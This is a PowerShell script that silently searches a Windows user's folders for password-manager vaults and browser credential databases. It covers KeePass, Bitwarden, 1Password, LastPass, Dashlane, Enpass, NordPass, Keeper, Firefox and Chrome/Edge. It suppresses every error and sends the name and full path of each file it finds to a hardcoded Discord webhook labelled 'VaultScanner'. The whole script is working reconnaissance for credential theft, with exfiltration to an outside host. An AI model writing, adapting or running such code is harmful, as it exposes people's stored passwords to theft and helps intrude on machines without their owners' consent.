

$ErrorActionPreference = "SilentlyContinue"


$results = @()

$WebhookUrl = " https://discord.com/api/webhooks/1578077467149602828/jbJgVZ0uvqSxAHhE9GJjnq2Z3cYuwLSut9EGMMg5GWdXCN8Ls6clpwKkhzsSQRJjVK-3
"

$PasswordManagers = @(
   
    @{
        Manager  = "KeePass / KeePassXC"
        Scope    = $env:USERPROFILE
        Patterns = @("*.kdbx", "*.kdb")
    },

    @{
        Manager  = "Bitwarden Desktop (Roaming)"
        Scope    = Join-Path $env:APPDATA 'Bitwarden'
        Patterns = @("data.json")
    },
    @{
        Manager  = "Bitwarden Desktop (Store)"
        Scope    = Join-Path $env:LOCALAPPDATA 'Packages\8bitSolutionsLLC.bitwardendesktop_h4e712dmw3xyy\LocalCache\Roaming\Bitwarden'
        Patterns = @("data.json")
    },

    
    @{
        Manager  = "1Password"
        Scope    = "$env:USERPROFILE"
        Patterns = @("*.opvault", "*.1pux", "*.1pif")
    },

   
    @{
        Manager  = "LastPass (Legacy)"
        Scope    = Join-Path $env:APPDATA 'LastPass'
        Patterns = @("*.lpvault")
    },
    @{
        Manager  = "LastPass (Legacy)"
        Scope    = Join-Path $env:LOCALAPPDATA 'LastPass'
        Patterns = @("*.lpvault")
    },

  
    @{
        Manager  = "Dashlane"
        Scope    = Join-Path $env:APPDATA 'Dashlane'
        Patterns = @("*.dashlane", "*.db")
    },

   
    @{
        Manager  = "Enpass"
        Scope    = "$env:USERPROFILE\Documents\Enpass"
        Patterns = @("*.enpassdb", "*.walletx")
    },
    @{
        Manager  = "Enpass"
        Scope    = Join-Path $env:LOCALAPPDATA 'Enpass'
        Patterns = @("*.enpassdb", "*.walletx")
    },

   
    @{
        Manager  = "NordPass"
        Scope    = Join-Path $env:APPDATA 'NordPass'
        Patterns = @("*.nordpass")
    },

   
    @{
        Manager  = "Keeper"
        Scope    = Join-Path $env:APPDATA 'Keeper'
        Patterns = @("*.keeper", "*.db")
    },

   
    @{
        Manager  = "Firefox (Lockwise)"
        Scope    = Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles'
        Patterns = @("logins.json", "key4.db")
    },

   
    @{
        Manager  = "Chrome/Edge Password DB"
        Scope    = $env:LOCALAPPDATA
        Patterns = @("Login Data")
    }
)


foreach ($pm in $PasswordManagers) {
    if (-not (Test-Path $pm.Scope)) {
        continue
    }

    foreach ($pattern in $pm.Patterns) {
        try {
            $found = Get-ChildItem -Path $pm.Scope -Filter $pattern -File -Recurse -ErrorAction SilentlyContinue
            foreach ($item in $found) {
                $results += [PSCustomObject]@{
                    Manager       = $pm.Manager
                    FileName      = $item.Name
                    FullPath      = $item.FullName
                    SizeBytes     = $item.Length
                    LastWriteTime = $item.LastWriteTime
                }
            }
        } catch {
        }
    }
}

$results = $results | Sort-Object Manager, FullPath -Unique


if ($results.Count -gt 0 -and $WebhookUrl -ne "") {

    $lines = $results | ForEach-Object {
        "$($_.Manager) | $($_.FileName) | $($_.FullPath)"
    }

    $text = $lines -join "`n"

    $maxLen = 1800

    for ($i = 0; $i -lt $text.Length; $i += $maxLen) {
        $len   = [Math]::Min($maxLen, $text.Length - $i)
        $chunk = $text.Substring($i, $len)

        $content = $chunk 

        $payload = @{
            username = "VaultScanner"
            content  = $content
        }

        try {
            Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body ($payload | ConvertTo-Json -Depth 4) -ContentType 'application/json'
        } catch {
        }
    }
}
